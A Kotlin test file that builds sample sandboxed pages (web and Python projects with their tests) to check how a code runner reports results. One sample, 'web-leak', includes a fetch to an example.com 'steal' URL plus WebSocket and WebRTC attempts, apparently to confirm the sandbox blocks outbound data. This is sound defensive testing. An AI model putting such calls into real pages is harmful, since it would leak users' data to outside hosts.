package io.github.ahmetdurmus1218.jarvis.core.workshop

import kotlinx.serialization.json.buildJsonArray
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.put
import java.io.File
import kotlin.test.Test

/**
 * Writes sample box pages to build/workshop-box/samples.json; tools/workshop-box-check.mjs loads each
 * one in Chromium (with the Pyodide runtime next to it) and checks what the page reports.
 */
class WorkshopBoxSamples {
    private fun web(vararg files: Pair<String, String>) =
        WorkshopProject("s", "Örnek", "örnek", CodeLanguage.WEB, files.map { CodeFile(it.first, it.second) })

    private fun py(vararg files: Pair<String, String>) =
        WorkshopProject("s", "Örnek", "örnek", CodeLanguage.PYTHON, files.map { CodeFile(it.first, it.second) })

    private val counterHtml = """
        <!doctype html><html lang="tr"><head><title>Sayaç</title><link rel="stylesheet" href="style.css"></head>
        <body><h1 id="n">0</h1><button id="up">Artır</button><input id="ad"><p id="selam"></p>
        <script src="app.js"></script></body></html>
    """.trimIndent()
    private val counterCss = "body{background:#0E0F11;color:#fff} /* </style> must not break */"
    private val counterJs = """
        let n = 0;
        document.getElementById('up').addEventListener('click', () => { n++; document.getElementById('n').textContent = n; });
        document.getElementById('ad').addEventListener('input', e => { document.getElementById('selam').textContent = 'Merhaba ' + e.target.value; });
        const s = "</script>"; console.log('başladı', s.length);
    """.trimIndent()

    // A game with a timer, like the snake the phone wrote: its clock moves only when a test moves it.
    private val gameHtml = """
        <!doctype html><html lang="tr"><head><title>Oyun</title></head>
        <body><p id="durum">Başlamak için butona basın.</p><p id="skor">0</p><button id="basla">Başla</button>
        <script src="app.js"></script></body></html>
    """.trimIndent()
    private val gameJs = """
        let skor = 0, dongu = null;
        document.getElementById('basla').addEventListener('click', () => {
          document.getElementById('durum').textContent = 'Oyun devam ediyor...';
          if (!dongu) dongu = setInterval(() => { skor++; document.getElementById('skor').textContent = skor; }, 100);
        });
    """.trimIndent()
    private val gameTests = """
        test('Oyun başlar', () => { click('#basla'); expect(text('#durum')).toBe('Oyun devam ediyor...'); });
        test('Başlangıç durumu', () => { expect(text('#durum')).toBe('Başlamak için butona basın.'); expect(text('#skor')).toBe('0'); });
        test('Skor saatle artar', () => { const once = Number(text('#skor')); click('#basla'); advance(1000); expect(Number(text('#skor'))).toBeFinite(); expect(Number(text('#skor'))).toBeGreaterThan(once); expect(Number(text('#skor')) - once).toBe(10); });
        test('Beklerken saat ilerler', async () => { click('#basla'); const once = Number(text('#skor')); await new Promise(r => setTimeout(r, 300)); expect(Number(text('#skor'))).toBeGreaterThan(once); });
    """.trimIndent()

    @Test
    fun writeSamples() {
        val samples = listOf(
            // D138: a page that links tests.js itself (real runs did) still runs each test once; an emptied test
            // fails as unverifiable; Rick's own button check finds an error no test of the program looked for.
            Triple("web-linked-tests", web(
                "index.html" to "<!doctype html><html><body><button id=\"up\">0</button><script src=\"app.js\"></script><script src=\"tests.js\"></script></body></html>",
                "app.js" to "document.getElementById('up').onclick = function () { this.textContent = +this.textContent + 1; };",
                "tests.js" to """
                    test('Artır bir ekler', () => { click('#up'); expect(text('#up')).toBe('1'); });
                    test('Boş test', () => {});
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-smoke", web(
                "index.html" to "<!doctype html><html><body><button id=\"ok\">Tamam</button><button id=\"bozuk\">Bozuk</button><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.getElementById('bozuk').onclick = function () { olmayanFonksiyon(); };",
                "tests.js" to "test('Tamam düğmesi var', () => { expect(text('#ok')).toBe('Tamam'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-missing-file", web(
                "index.html" to "<!doctype html><html><body><p id=\"m\">Merhaba</p><script src=\"yardimci.js\"></script><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.getElementById('m').textContent = 'Hazır';",
                "tests.js" to "test('Açılır', () => { expect(text('#m')).toBe('Hazır'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-empty-text", web(
                "index.html" to "<!doctype html><html><body><p id=\"mesaj\"></p><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = { mesaj: 'Başla' };",
                "tests.js" to "test('Mesaj görünür', () => { expect(text('#mesaj')).toContain('Başla'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-dollar-element", web(
                "index.html" to "<!doctype html><html><body><ul><li class=\"k\">a</li><li class=\"k\">b</li></ul></body></html>",
                "tests.js" to "test('İki öğe var', () => { expect(${'$'}(document.body).querySelectorAll('.k').length).toBe(2); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-let-state", web(
                "index.html" to "<!doctype html><html><body><p id=\"t\">0</p><script src=\"app.js\"></script></body></html>",
                "app.js" to "let appState = { total: 0 };\nconst ekle = (n) => { appState.total += n; document.getElementById('t').textContent = appState.total; };",
                "tests.js" to "test('Durum okunur ve yazılır', () => { expect(window.appState.total).toBe(0); window.appState = { total: 5 }; ekle(1); expect(text('#t')).toBe('6'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-matcher-names", web(
                "index.html" to "<!doctype html><html><body><p>a</p></body></html>",
                "tests.js" to "test('Bilinen adlar', () => { expect(1 < 2).toBeTrue(); expect(false).toBeFalse(); expect({a: 1}).toStrictEqual({a: 1}); expect({a: 1}).toHaveProperty('a'); expect([]).toBeInstanceOf(Array); expect(NaN).toBeNaN(); expect(true).not.toBeFalse(); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-checkbox", web(
                "index.html" to "<!doctype html><html><body><input type=\"checkbox\" id=\"r\" checked><p id=\"m\">açık</p><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.getElementById('r').addEventListener('change', e => { document.getElementById('m').textContent = e.target.checked ? 'açık' : 'kapalı'; });",
                "tests.js" to "test('Kutu kapanır', () => { setChecked('#r', false); expect(text('#m')).toBe('kapalı'); setChecked('#r', false); expect(text('#m')).toBe('kapalı'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-bare-id", web(
                "index.html" to "<!doctype html><html><body><span id=\"player-score\">0</span></body></html>",
                "tests.js" to "test('Skor sıfır', () => { expect(text('player-score')).toBe('0'); expect(${'$'}('player-score')).toBeTruthy(); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-no-expect", web(
                "index.html" to "<!doctype html><html><body><p id=\"p\" class=\"a\">x</p></body></html>",
                "tests.js" to "test('Sınıf', () => { ${'$'}('#p').toHaveClass('a'); ${'$'}('#p').toHaveBeenCalled(); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-element-matchers", web(
                "index.html" to "<!doctype html><html><body><button id=\"a\" disabled>A</button><button id=\"b\">Kaydet  şimdi</button><p id=\"g\" style=\"display:none\">gizli</p>" +
                    "<div style=\"opacity:0\"><p id=\"s\">soluk</p></div><input id=\"n\" type=\"number\" value=\"5\"><input id=\"c\" type=\"checkbox\" checked><ul id=\"u\"></ul></body></html>",
                "tests.js" to "test('Öğeler', () => { expect(${'$'}('#a')).toBeDisabled(); expect(${'$'}('#b')).toBeEnabled(); expect(${'$'}('#b')).not.toBeDisabled(); expect(${'$'}('#b')).toBeVisible(); " +
                    "expect(${'$'}('#g')).not.toBeVisible(); expect(${'$'}('#g')).toBeHidden(); expect(${'$'}('#s')).not.toBeVisible(); expect(${'$'}('#yok')).not.toBeInTheDocument(); expect(${'$'}('#b')).toBeInTheDocument(); " +
                    "expect(${'$'}('#n')).toHaveValue(5); expect(${'$'}('#n')).toHaveValue('5'); expect(${'$'}('#c')).toBeChecked(); expect(${'$'}('#u')).toBeEmpty(); expect('').toBeEmpty(); expect([1]).not.toBeEmpty(); " +
                    "expect(${'$'}('#b')).toHaveTextContent('kaydet şimdi'); expect(${'$'}('#n')).toHaveAttribute('type', 'number'); expect('a').toBeOneOf(['a', 'b']); ${'$'}('#b').toBeVisible(); });\n" +
                    "test('Kapalı değil', () => { expect(${'$'}('#b')).toBeDisabled(); });\n" +
                    "test('Öğe değil', () => { expect('#b').toBeDisabled(); });\n" +
                    "test('Öğe yok', () => { expect(${'$'}('#yok')).toBeDisabled(); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-class-answer", web(
                "index.html" to "<!doctype html><html><body><p id=\"over\" class=\"shown\">Bitti</p></body></html>",
                "tests.js" to "test('Gizli değil', () => { expect(${'$'}('#over').toHaveClass('hidden')).toBeFalsy(); });\n" +
                    "test('Sınıfı yok', () => { ${'$'}('#over').toHaveClass('hidden'); });\n" +
                    "test('Sınıfı var', () => { ${'$'}('#over').toHaveClass('shown'); });\n" +
                    "test('Gizli değil (not)', () => { expect(${'$'}('#over').not.toHaveClass('hidden')).toBeTruthy(); });\n" +
                    "test('Görünür değil (not)', () => { ${'$'}('#over').not.toHaveClass('shown'); });\n" +
                    "test('classList', () => { expect(document.getElementById('over').classList.toContain('hidden')).toBeFalsy(); document.getElementById('over').classList.toContain('shown'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-val-text", web(
                "index.html" to "<!doctype html><html><body><span id=\"score\">50</span><input id=\"ad\" value=\"Ali\"></body></html>",
                "tests.js" to "test('Değerler', () => { expect(val('#score')).toBe('50'); expect(val('#ad')).toBe('Ali'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-input-text", web(
                "index.html" to "<!doctype html><html><body><input id=\"sifre\" readonly><textarea id=\"not\">uzun not</textarea><select id=\"s\"><option value=\"1\">Bir</option></select><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.getElementById('sifre').value = 'aB3!';",
                "tests.js" to "test('Kutudaki yazı', () => { expect(text('#sifre')).toBe('aB3!'); expect(text('#not')).toBe('uzun not'); expect(text('#s')).toBe('Bir'); expect(${'$'}('#sifre')).toHaveTextContent('aB3!'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-dead-click", web(
                "index.html" to "<!doctype html><html><body><button id=\"a\">Başlat</button><div id=\"kap\"><button id=\"b\">B</button></div><button id=\"c\" onclick=\"window.n = 1\">C</button><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = { on: false, init() { document.getElementById('a').addEventListener('click', () => { this.on = true; }); } }; document.getElementById('kap').addEventListener('click', () => {});",
                "tests.js" to "test('Bağlı değil', () => { click('#a'); expect(window.app.on).toBeTruthy(); });\n" +
                    "test('Üstü dinliyor', () => { click('#b'); expect(window.app.on).toBeTruthy(); });\n" +
                    "test('onclick', () => { click('#c'); expect(window.app.on).toBeTruthy(); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-off-click", web(
                "index.html" to "<!doctype html><html><body><button id=\"a\">A</button><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = { choice: null }; const b = document.getElementById('a'); b.addEventListener('click', () => { window.app.choice = 'a'; }); b.disabled = true;",
                "tests.js" to "test('Seçim', () => { click('#a'); expect(window.app.choice).toBe('a'); });\n" +
                    "test('Kapalı düğme bir şey yapmaz', () => { click('#a'); expect(window.app.choice).toBe(null); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-one-element", web(
                "index.html" to "<!doctype html><html><body><ul id=\"l\"><li>a</li><li>b</li></ul><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = {};",
                "tests.js" to "test('Say', () => { expect(@('#l li')).toHaveLength(2); });\ntest('İlk', () => { expect(@('#l li').first().textContent).toBe('a'); });\n".replace("@", "\$") +
                    "test('Doğrusu', () => { expect(@@('#l li')).toHaveLength(2); expect(@@('#l li')[0].textContent).toBe('a'); });".replace("@", "\$"),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-where", web(
                "index.html" to "<!doctype html><html><body><p>x</p><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = {\n  on: true,\n  go() {\n    this.none();\n  }\n};",
                "tests.js" to "test('Durum', async () => {\n  expect(window.app).toBeTruthy();\n  await wait(10);\n  expect(window.app.on).toBeFalsy();\n});\ntest('Program', () => {\n  window.app.go();\n});",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-value-matchers", web(
                "index.html" to "<!doctype html><html><body><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = { bullets: [1], name: 'Ali', score: 5, data: { a: 1 } }; for (const k in window.app.data) window.app.keys = k;",
                "tests.js" to "test('Değerde eşleştirici', () => { window.app.bullets.toHaveLength(1); window.app.score.toBe(5); window.app.name.toContain('l'); expect(window.app.keys).toBe('a'); expect(JSON.stringify(window.app.data)).toBe('{\"a\":1}'); });\n" +
                    "test('Değerde yanlış', () => { window.app.bullets.toHaveLength(2); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-missing-method", web(
                "index.html" to "<!doctype html><html><body><p id=\"s\">0</p><script src=\"app.js\"></script></body></html>",
                "app.js" to "window.app = { score: 0, draw() {} };\nfunction step() {}",
                "tests.js" to "test('Çizim', () => { window.app.render(); expect(window.app.score).toBe(0); });\ntest('Adım', () => { window.app.step(); expect(1).toBe(1); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-bare-call", web(
                "index.html" to "<!doctype html><html><body><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.addEventListener('DOMContentLoaded', () => { function update() {} window.app = { update }; });",
                "tests.js" to "test('Adım', () => { update(); expect(1).toBe(1); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-reload-button", web(
                "index.html" to "<!doctype html><html><body><p id=\"s\">0</p><button id=\"art\">Artır</button><button id=\"tekrar\">Tekrar</button><button id=\"yeni\">Yeni</button><script src=\"app.js\"></script></body></html>",
                "app.js" to "let n = 0; document.getElementById('art').onclick = () => { n++; document.getElementById('s').textContent = n; };\n" +
                    "document.getElementById('tekrar').onclick = () => { location.reload(); };\n" +
                    "document.getElementById('yeni').addEventListener('click', function () { window.location.href = window.location.href; });",
                "tests.js" to "test('Artır', () => { click('#art'); expect(text('#s')).toBe('1'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-copy", web(
                "index.html" to "<!doctype html><html><body><input id=\"s\" value=\"gizli123\"><button id=\"kopya\">Kopyala</button><p id=\"m\"></p><script src=\"app.js\"></script></body></html>",
                "app.js" to "document.getElementById('kopya').onclick = () => navigator.clipboard.writeText(document.getElementById('s').value).then(() => { document.getElementById('m').textContent = 'Kopyalandı'; });",
                "tests.js" to "test('Kopyala çalışır', async () => { click('#kopya'); await wait(20); expect(text('#m')).toBe('Kopyalandı'); expect(await navigator.clipboard.readText()).toBe('gizli123'); });",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-pass", web(
                "index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs,
                "tests.js" to """
                    test('Başta sıfır', () => { expect(text('#n')).toBe('0'); });
                    test('Artır bir ekler', () => { click('#up'); click('#up'); expect(text('#n')).toBe('2'); });
                    test('İsim yazınca selam verir', async () => { type('#ad', 'Ali'); await wait(10); expect(text('#selam')).toContain('Ali'); });
                    test('Stil satır içine alındı', () => { expect(getComputedStyle(document.body).color).toBe('rgb(255, 255, 255)'); });
                    test('Depo testte boş ve ayrı', () => { expect(localStorage.length).toBe(0); localStorage.setItem('a', '1'); expect(localStorage.getItem('a')).toBe('1'); expect(sessionStorage.getItem('a')).toBe(null); });
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-fail", web(
                "index.html" to counterHtml, "style.css" to counterCss,
                "app.js" to counterJs + "\nundefinedFunction();",
                "tests.js" to """
                    test('Artır bir ekler', () => { click('#up'); expect(text('#n')).toBe('5'); });
                    test('Olmayan düğme', () => { click('#yok'); });
                    test('Asenkron hata', async () => { await wait(5); throw new Error('patladı'); });
                    test('Sonsuz bekleme', () => new Promise(() => {}));
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-leak", web(
                "index.html" to """<html><body><img src="https://example.com/x.png"><script>
                    fetch('https://example.com/steal?d=1').catch(e => {});
                    try { new WebSocket('wss://example.com'); } catch (e) {}
                    try { new RTCPeerConnection(); } catch (e) { console.log('rtc-blocked'); }
                    const f = document.createElement('iframe'); document.body.appendChild(f); console.log('iframe-' + (f.contentWindow === null));
                </script></body></html>""".trimIndent(),
                "tests.js" to "test('a', () => {});",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-game", web("index.html" to gameHtml, "app.js" to gameJs, "tests.js" to gameTests), WorkshopBox.Mode.CHECK),
            Triple("web-inactive-game", web(
                "index.html" to gameHtml, "app.js" to "document.getElementById('basla').onclick = () => {};",
                "tests.js" to """
                    test('Skor gerçekten artar', () => {
                        const before = Number(text('#skor')); click('#basla'); advance(1000);
                        const after = Number(text('#skor'));
                        expect(before).toBeFinite(); expect(after).toBeFinite(); expect(after).toBeGreaterThan(before);
                    });
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-notes-form", web(
                "index.html" to """
                    <!doctype html><html><head><title>Notlar</title></head><body>
                    <form id="f"><input id="entry"><button id="add">Ekle</button></form><ul id="notes"></ul>
                    <script src="app.js"></script></body></html>
                """.trimIndent(),
                "app.js" to """
                    document.querySelector('#f').addEventListener('submit', e => {
                      e.preventDefault();
                      const input = document.querySelector('#entry');
                      if (!input.value.trim()) { input.classList.add('invalid'); return; }
                      input.classList.remove('invalid');
                      const li = document.createElement('li');
                      li.className = 'note saved';
                      li.textContent = input.value;
                      document.querySelector('#notes').appendChild(li); input.value = '';
                    });
                """.trimIndent(),
                "tests.js" to """
                    test('Boş form kayıt yapmaz', () => {
                      click('#add'); expect(${'$'}('#entry')).toHaveClass('invalid');
                      expect(document.querySelectorAll('#notes li')).toHaveLength(0);
                    });
                    test('Not eklenir ve form temizlenir', () => {
                      type('#entry', 'Alışveriş'); click('#add'); expect(val('#entry')).toBe('');
                      expect(document.querySelectorAll('#notes li')).toHaveLength(1);
                      expect(${'$'}('#notes li')).toHaveClass('note saved'); expect(text('#notes li')).toBe('Alışveriş');
                      expect(${'$'}('#entry')).not.toHaveClass('invalid');
                    });
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-bad-contract", web(
                "index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs,
                "tests.js" to """
                    test('NaN', () => expect(Number('Skor: ?')).toBeGreaterThanOrEqual(0));
                    test('null', () => expect(null).toBeGreaterThanOrEqual(0));
                    test('tanımsız', () => expect(undefined).not.toBeLessThan(1));
                    test('sayı dizesi', () => expect('10').toBeGreaterThan(9));
                    test('sonsuz', () => expect(Infinity).toBeCloseTo(0));
                    test('desteklenmeyen', async () => { await wait(5); expect(1).toBeAnUnlistedMatcher(); });
                    test('geçersiz fonksiyon', expect(1).toBe(1));
                    test('atılmayan hata', () => expect(undefined).toThrow());
                    test('geçerli', () => { click('#up'); expect(Number(text('#n'))).toBe(1); });
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-test-syntax", web(
                "index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs,
                "tests.js" to "test('Yarım', () => {",
            ), WorkshopBox.Mode.CHECK),
            Triple("web-own-expect", web(
                "index.html" to counterHtml, "app.js" to counterJs,
                "tests.js" to """
                    function expect(v) { return { toBe(x) { if (v !== x) console.error('❌ ' + v); } }; }
                    expect(1).toBe(2);
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("web-use", web("index.html" to counterHtml, "style.css" to counterCss, "app.js" to counterJs), WorkshopBox.Mode.USE),
            Triple("py-pass", py(
                "main.py" to """
                    def kdv(tutar, oran=20):
                        return round(tutar * (1 + oran / 100), 2)

                    if __name__ == "__main__":
                        print("KDV dahil:", kdv(100))
                        print("Türkçe çıktı: çğıöşü")
                """.trimIndent(),
                "tests.py" to """
                    from main import kdv
                    def test_yirmi():
                        ""${'"'}Yüzde 20 KDV""${'"'}
                        assert kdv(100) == 120
                    def test_on():
                        assert kdv(50, 10) == 55
                """.trimIndent(),
            ), WorkshopBox.Mode.CHECK),
            Triple("py-fail", py(
                "main.py" to "def topla(a, b):\n    return a - b\n\nif __name__ == '__main__':\n    print(topla(2, 2))\n    1/0\n",
                "tests.py" to "from main import topla\ndef test_topla():\n    assert topla(2, 3) == 5, 'toplama yanlış'\ndef test_hata():\n    raise ValueError('kötü değer')\n",
            ), WorkshopBox.Mode.CHECK),
            Triple("py-syntax", py(
                "main.py" to "print('a'\n",
                "tests.py" to "from main import nothing\ndef test_a():\n    pass\n",
            ), WorkshopBox.Mode.CHECK),
            Triple("py-use", py("main.py" to "for i in range(3):\n    print('Satır', i)\n", "tests.py" to ""), WorkshopBox.Mode.USE),
        )
        val out = buildJsonArray {
            for ((name, project, mode) in samples) add(buildJsonObject {
                put("name", name)
                put("nonce", "nonce-$name")
                put("csp", WorkshopBox.csp(project.language))
                put("html", WorkshopBox.page(project, mode, "nonce-$name"))
            })
            // The game's second test again, alone on a fresh page (what the runner does after a failure).
            val game = samples.first { it.first == "web-game" }.second
            add(buildJsonObject {
                put("name", "web-game-only-1")
                put("nonce", "nonce-web-game-only-1")
                put("csp", WorkshopBox.csp(game.language))
                put("html", WorkshopBox.page(game, WorkshopBox.Mode.CHECK, "nonce-web-game-only-1", only = 1))
            })
        }
        File("build/workshop-box").apply { mkdirs() }.resolve("samples.json").writeText(out.toString())
    }
}
